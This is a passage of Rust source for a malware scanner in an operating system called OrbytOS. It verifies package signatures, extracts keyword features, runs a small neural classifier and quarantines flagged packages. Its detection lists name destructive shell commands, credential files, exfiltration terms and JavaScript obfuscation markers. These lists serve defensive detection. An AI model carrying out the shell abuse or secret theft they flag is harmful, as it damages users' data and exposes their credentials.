//! **AppCheck** — verificación de firmas KeySign y detección de malware con IA
//! entrenada específicamente para paquetes `.orp` / `.orb` / `.js` de OrbytOS.

use alloc::collections::BTreeMap;
use alloc::format;
use alloc::string::String;
use alloc::vec::Vec;
use orbyt_gfx::font::{draw_text, draw_text_clipped, measure_text, FontStyle};
use orbyt_gfx::shapes::{draw_soft_shadow, fill_rounded_rect, stroke_rounded_rect};
use orbyt_gfx::{Canvas, Color, Rect};
use orbyt_kernel::ps2::{KeyCode, KeyEvent};
use orbyt_kernel::random::sha256;
use orbyt_kernel::{fs, persist};

use crate::appcheck_model::{
    B1, B2, EXPLAIN_W, FAM_B, FAM_W, FEATURE_DESCS, HIDDEN_DIM, NUM_FAMILIES, NUM_FEATURES, W1,
    W2,
};
use crate::apps::dolphin;
use crate::javakit_rt::{exp, ln, sqrt};
use crate::keysign::{self, PendingLaunch, VerifyStatus};
use crate::orp::{self, OrpPackage};
use crate::theme::Theme;

pub const APPCHECK_DIR: &str = "/Users/orbyt/.appcheck";
pub const SAMPLES_DB: &str = "/Users/orbyt/.appcheck/samples.db";
pub const QUARANTINE_DIR: &str = "/Users/orbyt/.appcheck/quarantine";

const MAX_LOCAL_SAMPLES: usize = 256;

const OFFICIAL_IDS: [&str; 10] = [
    "camera",
    "dolphin",
    "craft",
    "oreo",
    "settings",
    "keysign",
    "appcheck",
    "explorer",
    "system",
    "terminal",
];

// ───────────────────────────── Data Types ─────────────────────────────

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum ThreatFamily {
    Clean,
    Stealer,
    Spyware,
    Ransomware,
    ShellAbuse,
    Dropper,
    Sabotage,
    TamperedSignature,
}

impl ThreatFamily {
    pub fn from_index(idx: usize) -> Self {
        match idx {
            1 => Self::Stealer,
            2 => Self::Spyware,
            3 => Self::Ransomware,
            4 => Self::ShellAbuse,
            5 => Self::Dropper,
            6 => Self::Sabotage,
            _ => Self::Clean,
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Self::Clean => "Limpio",
            Self::Stealer => "Stealer (Robo de datos)",
            Self::Spyware => "Spyware (Espionaje)",
            Self::Ransomware => "Ransomware (Cifrado/Borrado)",
            Self::ShellAbuse => "ShellAbuse (Abuso de consola)",
            Self::Dropper => "Dropper / Suplantación",
            Self::Sabotage => "Sabotage / Ofuscación",
            Self::TamperedSignature => "Firma alterada",
        }
    }

    pub fn short_label(self) -> &'static str {
        match self {
            Self::Clean => "Limpio",
            Self::Stealer => "Stealer",
            Self::Spyware => "Spyware",
            Self::Ransomware => "Ransomware",
            Self::ShellAbuse => "ShellAbuse",
            Self::Dropper => "Dropper",
            Self::Sabotage => "Sabotage",
            Self::TamperedSignature => "Firma alterada",
        }
    }

    pub fn description(self) -> &'static str {
        match self {
            Self::Clean => "No se detectaron comportamientos maliciosos conocidos.",
            Self::Stealer => "Intenta leer claves, cuentas o cookies del sistema y enviarlas por red.",
            Self::Spyware => "Accede a cámara, micrófono o portapapeles con exfiltración remota.",
            Self::Ransomware => "Elimina o sobrescribe archivos del usuario en bucle o exige rescate.",
            Self::ShellAbuse => "Ejecuta comandos peligrosos o encadenados en OrbytShell.",
            Self::Dropper => "Descarga e instala paquetes externos sin control o suplanta apps oficiales.",
            Self::Sabotage => "Provoca bucles infinitos, bloqueo/apagado de pantalla u ofuscación JS.",
            Self::TamperedSignature => "La firma criptográfica KeySign no coincide con el contenido.",
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum Severity {
    Info,
    Warning,
    High,
    Critical,
}

impl Severity {
    pub fn label(self) -> &'static str {
        match self {
            Self::Info => "INFO",
            Self::Warning => "AVISO",
            Self::High => "ALTO",
            Self::Critical => "CRÍTICO",
        }
    }
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub code: &'static str,
    pub severity: Severity,
    pub title: String,
    pub detail: String,
    pub file: Option<String>,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Verdict {
    Trusted,
    UnverifiedClean,
    Suspicious,
    Malware,
}

impl Verdict {
    pub fn short_label(self) -> &'static str {
        match self {
            Self::Trusted => "Verificado y seguro",
            Self::UnverifiedClean => "Sin firmar (código limpio)",
            Self::Suspicious => "Sospechoso",
            Self::Malware => "MALWARE DETECTADO",
        }
    }

    pub fn is_safe_to_autorun(self) -> bool {
        self == Self::Trusted
    }
}

#[derive(Clone, Debug)]
pub struct AppCheckReport {
    pub app_id: String,
    pub app_name: String,
    pub version: String,
    pub author: String,
    pub sha256: String,
    pub signature: VerifyStatus,
    pub verdict: Verdict,
    pub malware_score: u8,
    pub ml_probability: u8,
    pub threat_family: ThreatFamily,
    pub family_confidence: u8,
    pub findings: Vec<Finding>,
    pub scanned_files: usize,
    pub features: [f32; NUM_FEATURES],
}

#[derive(Clone, Debug)]
pub struct LocalSample {
    pub sha256: String,
    pub is_malware: bool,
    pub app_id: String,
    pub name: String,
    pub features: [f32; NUM_FEATURES],
}

// ───────────────────────────── Feature Extractor (1:1 with train_appcheck.py) ─────────────────────────────

fn is_text_path(path: &str) -> bool {
    let low = path.to_ascii_lowercase();
    low.ends_with(".orb")
        || low.ends_with(".js")
        || low.ends_with(".txt")
        || low.ends_with(".json")
        || low.ends_with(".css")
        || low.ends_with(".ks")
        || low.ends_with(".md")
        || low.ends_with(".html")
        || low.ends_with(".htm")
}

fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let n = data.len() as f64;
    let ln2 = ln(2.0);
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / n;
            ent -= p * (ln(p) / ln2);
        }
    }
    ent
}

fn count_substr(haystack: &str, needle: &str) -> usize {
    if needle.is_empty() {
        return 0;
    }
    haystack.matches(needle).count()
}

fn count_any(haystack: &str, needles: &[&str]) -> usize {
    needles.iter().map(|n| count_substr(haystack, n)).sum()
}

fn min1(v: f32) -> f32 {
    if v > 1.0 {
        1.0
    } else if v < 0.0 {
        0.0
    } else {
        v
    }
}

pub fn extract_features(pkg: &OrpPackage, sig: &VerifyStatus) -> ([f32; NUM_FEATURES], usize) {
    let mut f = [0.0f32; NUM_FEATURES];

    let is_official = matches!(sig, VerifyStatus::VerifiedOfficial { .. });
    let is_verified = sig.is_verified();

    f[0] = if matches!(sig, VerifyStatus::InvalidSignature { .. }) {
        1.0
    } else {
        0.0
    };
    f[1] = if matches!(sig, VerifyStatus::Unsigned) {
        1.0
    } else {
        0.0
    };
    f[2] = if is_verified { 1.0 } else { 0.0 };
    f[3] = if pkg.native && !is_official { 1.0 } else { 0.0 };

    let id_low = pkg.id.trim().to_ascii_lowercase();
    let auth_low = pkg.author.trim().to_ascii_lowercase();
    if !is_official && (auth_low.contains("orbytos") || OFFICIAL_IDS.iter().any(|&o| o == id_low)) {
        f[4] = 1.0;
    }

    let bad_entry = !pkg.native && !pkg.files.contains_key(&pkg.entry);
    let bad_path = pkg
        .files
        .keys()
        .any(|p| p.contains("..") || p.starts_with('/') || p.starts_with('.'));
    f[5] = if bad_entry || bad_path { 1.0 } else { 0.0 };

    let mut chunks: Vec<String> = Vec::new();
    let mut js_file_count = 0usize;
    let scanned_files = pkg.files.len();

    for (path, raw) in &pkg.files {
        if path.to_ascii_lowercase().ends_with(".js") {
            js_file_count += 1;
        }
        if raw.len() <= 65_536 && (is_text_path(path) || !raw.contains(&0)) {
            if let Ok(s) = core::str::from_utf8(raw) {
                chunks.push(String::from(s));
            }
        }
    }

    let text = chunks.join("\n");
    let low = text.to_lowercase();

    // Path targeting features [6..11]
    f[6] = min1(count_any(&low, &[".keysign", "device.key", "signed.db", "lists.db"]) as f32 / 2.0);
    f[7] = min1(
        count_any(
            &low,
            &[
                "/system",
                ".accountkit",
                ".orbit",
                ".appvault",
                ".app_perms",
                ".appcheck",
                ".trash",
                ".dock_pins",
            ],
        ) as f32
            / 2.0,
    );
    f[8] = min1(count_any(&low, &["/.appdata/", "/applications/"]) as f32 / 2.0);
    f[9] = min1(
        count_any(
            &low,
            &[
                "/users/",
                "/documents",
                "/pictures",
                "/notes",
                "/desktop",
                "/downloads",
                "/volumes",
            ],
        ) as f32
            / 3.0,
    );
    f[10] = min1(count_any(&low, &["../", "..\\", "%2e%2e"]) as f32 / 2.0);
    f[11] = min1((f[6] + f[7] + f[8] + f[10]) / 2.0);

    // OrbytScript Kit APIs [12..25]
    f[12] = min1(count_any(&low, &["netkit.post", "netkit.put", "netkit.patch", "netkit.request", "netkit.json"]) as f32 / 2.0);
    f[13] = min1(count_any(&low, &["netkit.get", "dolphinkit.download", "dolphinkit.fetch"]) as f32 / 2.0);
    f[14] = min1(count_any(&low, &["consolekit.exec", "consolekit.run"]) as f32 / 2.0);
    f[15] = min1(count_any(&low, &["editkit.delete", "editkit.remove", "filekit.delete"]) as f32 / 2.0);
    f[16] = min1(
        count_any(&low, &["editkit.write", "editkit.replace", "editkit.append", "filekit.write"]) as f32
            / 3.0,
    );
    f[17] = min1(count_any(&low, &["camerakit.start", "camerakit.capture"]) as f32 / 2.0);
    f[18] = min1(count_any(&low, &["microkit.start", "microkit.record"]) as f32 / 2.0);
    f[19] = min1(count_any(&low, &["clipboardkit.get", "clipboardkit.paste"]) as f32 / 2.0);
    f[20] = min1(
        count_any(&low, &["accountkit.", "passkit.", "type=\"password\"", "type='password'"]) as f32
            / 2.0,
    );
    f[21] = min1(
        count_any(
            &low,
            &[
                "controlkit.lock",
                "controlkit.set_brightness",
                "controlkit.toggle_wifi",
                "controlkit.toggle_bluetooth",
                "controlkit.set_volume",
            ],
        ) as f32
            / 3.0,
    );
    f[22] = min1(count_any(&low, &["appinstallkit.install", "appinstallkit.request"]) as f32 / 2.0);
    f[23] = min1(
        count_any(
            &low,
            &[
                "audioxkit.beep",
                "audioxkit.tone",
                "notificationkit.notify",
                "notificationkit.send",
            ],
        ) as f32
            / 3.0,
    );
    f[24] = min1(
        (count_any(&low, &["javakit.eval", "javakit.run", "javakit.run_file"]) + js_file_count) as f32
            / 2.0,
    );
    f[25] = min1(count_any(&low, &["savekit.", "stylekit.", "appinfokit.", "systemkit."]) as f32 / 3.0);

    // Shell, Obfuscation, Behavioral indicators [26..37]
    f[26] = min1(
        count_any(
            &low,
            &[
                "rm -",
                "rm /",
                "kill ",
                "reboot",
                "shutdown",
                "poweroff",
                "nvme",
                "dmesg",
                "keysign ",
                "cat /",
                "mv /",
                "write /",
            ],
        ) as f32
            / 2.0,
    );

    let mut chain_hit = false;
    if f[14] > 0.0 {
        for line in low.lines() {
            if line.contains("consolekit")
                && (line.contains(';')
                    || line.contains("&&")
                    || line.contains("||")
                    || line.contains('|')
                    || line.contains('>'))
            {
                chain_hit = true;
                break;
            }
        }
    }
    f[27] = if chain_hit { 1.0 } else { 0.0 };

    f[28] = min1(
        count_any(
            &low,
            &[
                "eval(",
                "fromcharcode",
                "atob(",
                "btoa(",
                "\\x",
                "\\u00",
                "unescape(",
            ],
        ) as f32
            / 2.0,
    );
    f[29] = min1(
        count_any(
            &low,
            &[
                "ransom",
                "rescate",
                ".locked",
                ".enc",
                "decrypt",
                "bitcoin",
                "cifrad",
                "encrypt",
                "pagar",
                "wipe",
            ],
        ) as f32
            / 2.0,
    );
    f[30] = min1(
        count_any(
            &low,
            &[
                "contraseña",
                "contrasena",
                "password",
                "credencial",
                "token",
                "cookie",
                "clave privada",
                "secret",
            ],
        ) as f32
            / 2.0,
    );
    f[31] = if [
        "while true",
        "while (true)",
        "while(true)",
        "while (1)",
        "while(1)",
        "for (;;)",
        "for(;;)",
        "repeat ",
    ]
    .iter()
    .any(|p| low.contains(p))
    {
        1.0
    } else {
        0.0
    };
    f[32] = min1(
        count_any(
            &low,
            &[
                "http://",
                "exfil",
                "c2",
                "payload",
                "dropper",
                "steal",
                "malware",
                "botnet",
                "evil",
                "attacker",
                "webhook",
            ],
        ) as f32
            / 2.0,
    );

    let mut max_tok_len = 0usize;
    for tok in low.split_whitespace() {
        if !(tok.starts_with("http://") || tok.starts_with("https://") || tok.starts_with("orbyt://"))
        {
            let char_len = tok.chars().count();
            if char_len > max_tok_len {
                max_tok_len = char_len;
            }
        }
    }
    let raw_bytes = text.as_bytes();
    f[33] = if max_tok_len >= 48 || (raw_bytes.len() >= 120 && shannon_entropy(raw_bytes) > 5.3) {
        1.0
    } else {
        0.0
    };

    f[34] = if low.contains("for ") || low.contains("while ") || low.contains("while(") {
        1.0
    } else {
        0.0
    };
    f[35] = if !pkg.native && !low.contains("ui {") && !low.contains("ui{") {
        1.0
    } else {
        0.0
    };

    let active_danger_kits = (f[12] > 0.0) as usize
        + (f[14] > 0.0) as usize
        + (f[15] > 0.0) as usize
        + (f[17] > 0.0 || f[18] > 0.0) as usize
        + (f[21] > 0.0) as usize
        + (f[22] > 0.0) as usize
        + (f[28] > 0.0) as usize;
    f[36] = min1(active_danger_kits as f32 / 4.0);
    f[37] = min1(
        count_any(
            &low,
            &[
                "vstack",
                "hstack",
                "card(",
                "title(",
                "muted(",
                "button(",
                "progress(",
                "toggle(",
                "badge(",
            ],
        ) as f32
            / 6.0,
    );

    // Interaction pairs [38..47]
    f[38] = if (f[12] > 0.0 || f[13] > 0.0) && (f[6] > 0.0 || f[7] > 0.0 || f[8] > 0.0) {
        1.0
    } else {
        0.0
    };
    f[39] = if (f[12] > 0.0 || f[13] > 0.0) && (f[17] > 0.0 || f[18] > 0.0) {
        1.0
    } else {
        0.0
    };
    f[40] = if f[12] > 0.0 && (f[19] > 0.0 || f[20] > 0.0 || f[30] > 0.0) {
        1.0
    } else {
        0.0
    };
    f[41] = if (f[15] > 0.0 || f[16] > 0.0)
        && (f[9] > 0.0 || f[29] > 0.0)
        && (f[31] > 0.0 || f[34] > 0.0 || f[29] > 0.0)
    {
        1.0
    } else {
        0.0
    };
    f[42] = if f[14] > 0.0
        && (f[26] > 0.0 || f[27] > 0.0 || f[6] > 0.0 || f[7] > 0.0 || f[10] > 0.0)
    {
        1.0
    } else {
        0.0
    };
    f[43] = if f[13] > 0.0 && f[22] > 0.0 { 1.0 } else { 0.0 };
    f[44] = if (f[21] > 0.0 && (f[31] > 0.0 || f[23] > 0.0 || f[29] > 0.0))
        || (f[31] > 0.0 && f[23] > 0.0)
    {
        1.0
    } else {
        0.0
    };
    f[45] = if f[24] > 0.0 && (f[28] > 0.0 || f[33] > 0.0) {
        1.0
    } else {
        0.0
    };
    f[46] = if f[0] > 0.0 || f[3] > 0.0 || f[4] > 0.0 {
        1.0
    } else {
        0.0
    };
    f[47] = if f[2] > 0.0
        && f[6] == 0.0
        && f[7] == 0.0
        && f[10] == 0.0
        && f[26] == 0.0
        && f[28] == 0.0
        && f[29] == 0.0
        && f[38] == 0.0
        && f[39] == 0.0
        && f[40] == 0.0
        && f[41] == 0.0
        && f[42] == 0.0
        && f[43] == 0.0
        && f[44] == 0.0
    {
        1.0
    } else {
        0.0
    };

    (f, scanned_files)
}

// ───────────────────────────── Neural Network Inference ─────────────────────────────

fn sigmoid_f64(z: f64) -> f64 {
    if z >= 0.0 {
        let ez = exp(-z);
        1.0 / (1.0 + ez)
    } else {
        let ez = exp(z);
        ez / (1.0 + ez)
    }
}

pub fn run_ml(features: &[f32; NUM_FEATURES]) -> (f32, ThreatFamily, u8) {
    let mut hidden = [0.0f64; HIDDEN_DIM];
    for j in 0..HIDDEN_DIM {
        let mut acc = B1[j] as f64;
        let row_off = j * NUM_FEATURES;
        for i in 0..NUM_FEATURES {
            acc += (W1[row_off + i] as f64) * (features[i] as f64);
        }
        hidden[j] = if acc > 0.0 { acc } else { 0.0 };
    }
    let mut logit = B2 as f64;
    for j in 0..HIDDEN_DIM {
        logit += (W2[j] as f64) * hidden[j];
    }
    let prob = sigmoid_f64(logit) as f32;

    // 7-class family softmax
    let mut fam_logits = [0.0f64; NUM_FAMILIES];
    let mut max_l = -1e9f64;
    for c in 0..NUM_FAMILIES {
        let mut acc = FAM_B[c] as f64;
        let row_off = c * NUM_FEATURES;
        for i in 0..NUM_FEATURES {
            acc += (FAM_W[row_off + i] as f64) * (features[i] as f64);
        }
        fam_logits[c] = acc;
        if acc > max_l {
            max_l = acc;
        }
    }
    let mut fam_exps = [0.0f64; NUM_FAMILIES];
    let mut sum_e = 0.0f64;
    for c in 0..NUM_FAMILIES {
        let e = exp(fam_logits[c] - max_l);
        fam_exps[c] = e;
        sum_e += e;
    }
    let mut best_c = 0usize;
    let mut best_p = 0.0f64;
    for c in 0..NUM_FAMILIES {
        let p = fam_exps[c] / sum_e.max(1e-9);
        if p > best_p {
            best_p = p;
            best_c = c;
        }
    }
    let conf = (best_p * 100.0 + 0.5) as u8;
    (prob, ThreatFamily::from_index(best_c), conf.min(100))
}

// ───────────────────────────── Local Learning & Quarantine ─────────────────────────────

pub fn load_local_samples() -> Vec<LocalSample> {
    let Ok(text) = fs::read_to_string(SAMPLES_DB) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line == "APPCHECK_SAMPLES_V1" {
            continue;
        }
        let parts: Vec<&str> = line.split('\t').collect();
        if parts.len() < 5 {
            continue;
        }
        let sha = parts[0].trim().to_ascii_lowercase();
        if !keysign::is_valid_hex64(&sha) {
            continue;
        }
        let is_malware = parts[1].trim().eq_ignore_ascii_case("malware");
        let app_id = orp::sanitize_id(parts[2]);
        let name = String::from(parts[3].trim());
        let mut feats = [0.0f32; NUM_FEATURES];
        let mut count = 0usize;
        for (idx, val_s) in parts[4].split(',').enumerate() {
            if idx >= NUM_FEATURES {
                break;
            }
            if let Ok(v) = val_s.trim().parse::<f32>() {
                feats[idx] = min1(v);
                count += 1;
            }
        }
        if count == NUM_FEATURES && out.len() < MAX_LOCAL_SAMPLES {
            out.push(LocalSample {
                sha256: sha,
                is_malware,
                app_id,
                name,
                features: feats,
            });
        }
    }
    out
}

fn save_local_samples(samples: &[LocalSample]) -> Result<(), String> {
    let mut out = String::from("APPCHECK_SAMPLES_V1\n");
    for s in samples.iter().take(MAX_LOCAL_SAMPLES) {
        let mut fvec = String::new();
        for i in 0..NUM_FEATURES {
            if i > 0 {
                fvec.push(',');
            }
            let q = ((s.features[i] * 1000.0) + 0.5) as i32;
            let whole = q / 1000;
            let frac = q % 1000;
            fvec.push_str(&format!("{}.{:03}", whole, frac));
        }
        let lbl = if s.is_malware { "malware" } else { "safe" };
        let clean_name = s.name.replace(['\t', '\r', '\n'], " ");
        out.push_str(&format!(
            "{}\t{}\t{}\t{}\t{}\n",
            s.sha256, lbl, s.app_id, clean_name, fvec
        ));
    }
    let _ = fs::mkdir(APPCHECK_DIR);
    fs::write_file(SAMPLES_DB, out.as_bytes()).map_err(String::from)?;
    persist::mark_dirty();
    Ok(())
}

fn cosine_sim(a: &[f32; NUM_FEATURES], b: &[f32; NUM_FEATURES]) -> f32 {
    let mut dot = 0.0f64;
    let mut na = 0.0f64;
    let mut nb = 0.0f64;
    for i in 0..NUM_FEATURES {
        let x = a[i] as f64;
        let y = b[i] as f64;
        dot += x * y;
        na += x * x;
        nb += y * y;
    }
    if na <= 1e-9 || nb <= 1e-9 {
        return 0.0;
    }
    (dot / (sqrt(na) * sqrt(nb))) as f32
}

pub fn resolve_target_orp(target: &str, cwd: &str) -> Result<(OrpPackage, String), String> {
    let clean = dolphin::strip_wrappers(target);
    if clean.is_empty() {
        return Err(String::from("Indica una ruta .orp o el ID de una app instalada"));
    }
    if !clean.contains('/') && !clean.contains('.') {
        if let Some(info) = orp::find_by_id(clean) {
            let bytes = fs::read_file(&info.pkg_path).map_err(String::from)?;
            let pkg = orp::decode_orp(&bytes).map_err(String::from)?;
            return Ok((pkg, info.pkg_path));
        }
    }
    let norm = fs::normalize_path(cwd, clean);
    if fs::exists(&norm) && !fs::is_dir(&norm) {
        let bytes = fs::read_file(&norm).map_err(String::from)?;
        let pkg = orp::decode_orp(&bytes).map_err(String::from)?;
        return Ok((pkg, norm));
    }
    if let Some(info) = orp::find_by_id(clean) {
        let bytes = fs::read_file(&info.pkg_path).map_err(String::from)?;
        let pkg = orp::decode_orp(&bytes).map_err(String::from)?;
        return Ok((pkg, info.pkg_path));
    }
    Err(format!("No se encontró el paquete o app '{}'", clean))
}

pub fn train_local_sample(is_malware: bool, target: &str, cwd: &str) -> Result<LocalSample, String> {
    if fs::sandboxed() {
        return Err(String::from(
            "AppCheck: una app en AppVault no puede modificar el entrenamiento local",
        ));
    }
    let (pkg, _) = resolve_target_orp(target, cwd)?;
    let sig = keysign::verify_package(&pkg);
    let sha = keysign::canonical_package_hash_hex(&pkg);
    let (features, _) = extract_features(&pkg, &sig);
    let sample = LocalSample {
        sha256: sha,
        is_malware,
        app_id: pkg.id.clone(),
        name: pkg.name.clone(),
        features,
    };
    let mut all = load_local_samples();
    if let Some(existing) = all.iter_mut().find(|s| s.sha256 == sample.sha256) {
        *existing = sample.clone();
    } else {
        if all.len() >= MAX_LOCAL_SAMPLES {
            all.remove(0);
        }
        all.push(sample.clone());
    }
    save_local_samples(&all)?;
    Ok(sample)
}

pub fn forget_local_sample(hash_prefix: &str) -> Result<LocalSample, String> {
    if fs::sandboxed() {
        return Err(String::from(
            "AppCheck: una app en AppVault no puede modificar muestras locales",
        ));
    }
    let pref = hash_prefix.trim().to_ascii_lowercase();
    if pref.len() < 4 {
        return Err(String::from("Indica al menos 4 caracteres del SHA-256 o el ID"));
    }
    let mut all = load_local_samples();
    let Some(pos) = all
        .iter()
        .position(|s| s.sha256.starts_with(&pref) || s.app_id.eq_ignore_ascii_case(&pref))
    else {
        return Err(format!("No se encontró ninguna muestra local con '{}'", hash_prefix));
    };
    let removed = all.remove(pos);
    save_local_samples(&all)?;
    Ok(removed)
}

pub fn quarantine_orp_file(path: &str) -> Result<String, String> {
    if fs::sandboxed() {
        return Err(String::from(
            "AppCheck: una app en AppVault no puede poner archivos en cuarentena",
        ));
    }
    let norm = fs::normalize_path("/", path.trim());
    let bytes = fs::read_file(&norm).map_err(|e| format!("{}: {}", norm, e))?;
    let (app_id, hash8) = match orp::decode_orp(&bytes) {
        Ok(pkg) => {
            let h = keysign::canonical_package_hash_hex(&pkg);
            (pkg.id, String::from(&h[..8.min(h.len())]))
        }
        Err(_) => {
            let h = keysign::hex_encode(&sha256(&bytes));
            (String::from("archivo"), String::from(&h[..8.min(h.len())]))
        }
    };
    let _ = fs::mkdir(APPCHECK_DIR);
    let _ = fs::mkdir(QUARANTINE_DIR);
    let q_name = format!("{}_{}.orp", app_id, hash8);
    let q_path = format!("{}/{}", QUARANTINE_DIR, q_name);
    fs::write_file(&q_path, &bytes).map_err(String::from)?;
    let _ = fs::remove(&norm);

    let installed_path = format!("{}/{}.orp", orp::APPS_DIR, app_id);
    if installed_path != norm && fs::exists(&installed_path) {
        let _ = fs::remove(&installed_path);
    }
    orp::rescan_applications();
    persist::mark_dirty();
    Ok(q_path)
}

pub fn list_quarantined() -> Vec<(String, usize)> {
    let entries = fs::list_dir(QUARANTINE_DIR).unwrap_or_default();
    let mut out = Vec::new();
    for e in entries {
        if !e.is_dir {
            let p = format!("{}/{}", QUARANTINE_DIR, e.name);
            let sz = fs::read_file(&p).map(|b| b.len()).unwrap_or(0);
            out.push((e.name, sz));
        }
    }
    out
}

pub fn delete_quarantined(name: &str) -> Result<(), String> {
    if fs::sandboxed() {
        return Err(String::from("AppCheck: permiso denegado dentro de AppVault"));
    }
    let clean = name.trim().rsplit('/').next().unwrap_or(name.trim());
    if clean.is_empty() {
        return Err(String::from("Nombre de archivo inválido"));
    }
    let p = format!("{}/{}", QUARANTINE_DIR, clean);
    fs::remove(&p).map_err(String::from)?;
    persist::mark_dirty();
    Ok(())
}

// ───────────────────────────── Core Inspection Engine ─────────────────────────────

pub fn inspect_package(pkg: &OrpPackage) -> AppCheckReport {
    let sig = keysign::verify_package(pkg);
    let sha256_hex = keysign::canonical_package_hash_hex(pkg);
    let (features, scanned_files) = extract_features(pkg, &sig);
    let (ml_prob, mut family, mut fam_conf) = run_ml(&features);

    let ml_pct = (ml_prob * 100.0 + 0.5).clamp(0.0, 100.0) as u8;
    let ml_scaled: u8 = match &sig {
        VerifyStatus::VerifiedOfficial { .. } | VerifyStatus::VerifiedList { .. } => {
            (ml_pct / 5).min(10)
        }
        VerifyStatus::VerifiedCraftDeveloper { .. } => ((ml_pct as u16 * 30) / 100) as u8,
        VerifyStatus::AcceptedIndependent { .. }
        | VerifyStatus::VerifiedLocal { .. }
        | VerifyStatus::IndependentDeveloper { .. } => ((ml_pct as u16 * 45) / 100) as u8,
        VerifyStatus::Unsigned => ((ml_pct as u16 * 60) / 100) as u8,
        VerifyStatus::BlockedMalware { .. } | VerifyStatus::InvalidSignature { .. } => ml_pct,
    };
    let mut score: u8 = ml_scaled;
    let mut findings: Vec<Finding> = Vec::new();
    let mut force_malware = false;
    let mut force_suspicious = false;

    let low = {
        let mut chunks: Vec<String> = Vec::new();
        for (path, raw) in &pkg.files {
            if raw.len() <= 65_536 && (is_text_path(path) || !raw.contains(&0)) {
                if let Ok(s) = core::str::from_utf8(raw) {
                    chunks.push(String::from(s));
                }
            }
        }
        chunks.join("\n").to_lowercase()
    };

    // 1. KeySign Signature Assessment
    match &sig {
        VerifyStatus::VerifiedOfficial { issuer, cert_id, .. } => {
            findings.push(Finding {
                code: "KEYSIGN_OFFICIAL",
                severity: Severity::Info,
                title: String::from("Firma oficial de OrbytOS válida"),
                detail: format!("{} ({})", issuer, cert_id),
                file: None,
            });
        }
        VerifyStatus::VerifiedList { list_id, issuer, .. } => {
            findings.push(Finding {
                code: "KEYSIGN_LIST",
                severity: Severity::Info,
                title: format!("Verificado por lista .ks '{}'", list_id),
                detail: issuer.clone(),
                file: None,
            });
        }
        VerifyStatus::VerifiedCraftDeveloper { issuer, cert_id, .. } => {
            findings.push(Finding {
                code: "KEYSIGN_CRAFT_DEV",
                severity: Severity::Info,
                title: String::from("Craft Developer aprobado en OrbytAccount"),
                detail: format!("{} ({})", issuer, cert_id),
                file: None,
            });
        }
        VerifyStatus::AcceptedIndependent { issuer, cert_id } => {
            findings.push(Finding {
                code: "KEYSIGN_ACCEPTED_INDEP",
                severity: Severity::Info,
                title: String::from("Desarrollador independiente aceptado"),
                detail: format!("{} ({})", issuer, cert_id),
                file: None,
            });
        }
        VerifyStatus::VerifiedLocal { issuer, cert_id, .. } => {
            findings.push(Finding {
                code: "KEYSIGN_LOCAL",
                severity: Severity::Info,
                title: String::from("Firmado localmente en este OrbytOS"),
                detail: format!("{} ({})", issuer, cert_id),
                file: None,
            });
        }
        VerifyStatus::IndependentDeveloper { issuer, cert_id, .. } => {
            findings.push(Finding {
                code: "KEYSIGN_INDEPENDENT",
                severity: Severity::Warning,
                title: String::from("Desarrollador independiente (no está en lista .ks)"),
                detail: format!("{} ({})", issuer, cert_id),
                file: None,
            });
        }
        VerifyStatus::BlockedMalware { cert_id, reason, .. } => {
            force_malware = true;
            score = score.max(98);
            if family == ThreatFamily::Clean {
                family = ThreatFamily::TamperedSignature;
                fam_conf = 98;
            }
            findings.push(Finding {
                code: "KEYSIGN_BLOCKED",
                severity: Severity::Critical,
                title: String::from("Certificado bloqueado por malware (KeySign)"),
                detail: format!("{} ({})", reason, cert_id),
                file: None,
            });
        }
        VerifyStatus::Unsigned => {
            findings.push(Finding {
                code: "KEYSIGN_UNSIGNED",
                severity: Severity::Warning,
                title: String::from("Paquete sin firma criptográfica KeySign"),
                detail: String::from("No pertenece a una lista .ks ni está firmado en este dispositivo"),
                file: None,
            });
        }
        VerifyStatus::InvalidSignature { reason } => {
            force_suspicious = true;
            score = score.max(75);
            if family == ThreatFamily::Clean {
                family = ThreatFamily::TamperedSignature;
                fam_conf = 90;
            }
            findings.push(Finding {
                code: "KEYSIGN_INVALID",
                severity: Severity::High,
                title: String::from("Firma KeySign inválida o modificada"),
                detail: reason.clone(),
                file: None,
            });
        }
    }

    // 2. Surgical Critical / High Rules (skipped for official / .ks-listed packages)
    let skip_heuristics = matches!(
        sig,
        VerifyStatus::VerifiedOfficial { .. } | VerifyStatus::VerifiedList { .. }
    );
    if !skip_heuristics {
        if features[3] > 0.0 {
            force_malware = true;
            score = score.max(95);
            if family == ThreatFamily::Clean {
                family = ThreatFamily::Dropper;
                fam_conf = 92;
            }
            findings.push(Finding {
                code: "NATIVE_UNVERIFIED",
                severity: Severity::Critical,
                title: String::from("Binario nativo sin firma oficial"),
                detail: String::from("Declara native=true sin certificado oficial de OrbytOS"),
                file: None,
            });
        }
        if features[4] > 0.0 {
            findings.push(Finding {
                code: "OFFICIAL_IMPERSONATION",
                severity: Severity::Warning,
                title: String::from("Autor o ID similar a app oficial"),
                detail: format!("Usa ID '{}' / autor '{}' sin firma oficial", pkg.id, pkg.author),
                file: None,
            });
        }
        if features[5] > 0.0 {
            score = score.max(40);
            findings.push(Finding {
                code: "ANOMALOUS_ARCHIVE",
                severity: Severity::Warning,
                title: String::from("Estructura de paquete .orp inusual"),
                detail: String::from("Rutas internas inválidas o punto de entrada inexistente"),
                file: None,
            });
        }
        let targets_cred_file = low.contains(".keysign")
            || low.contains("device.key")
            || low.contains(".keysafe")
            || low.contains("erikaccount_session")
            || low.contains(".accountkit");
        if features[12] > 0.0 && targets_cred_file {
            force_malware = true;
            score = score.max(94);
            findings.push(Finding {
                code: "STEALER_EXFIL",
                severity: Severity::Critical,
                title: String::from("Exfiltración de secretos KeySign / sistema"),
                detail: String::from("Combina lectura de archivos sensibles (.keysign, .keysafe, .accountkit) con envío por red"),
                file: None,
            });
        }
        if features[35] > 0.0 && features[17] > 0.0 && features[18] > 0.0 && features[12] > 0.0 {
            force_malware = true;
